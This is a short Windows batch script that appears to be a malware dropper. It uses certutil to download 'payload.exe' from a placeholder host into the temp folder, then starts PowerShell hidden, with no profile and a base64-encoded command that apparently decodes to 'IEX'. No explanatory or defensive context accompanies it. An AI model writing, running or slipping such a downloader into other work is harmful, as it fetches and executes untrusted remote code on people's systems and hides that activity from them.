@echo off
certutil -urlcache -f http://example.invalid/payload.exe "%TEMP%\p.exe"
powershell -nop -w hidden -enc SQBFAFgA
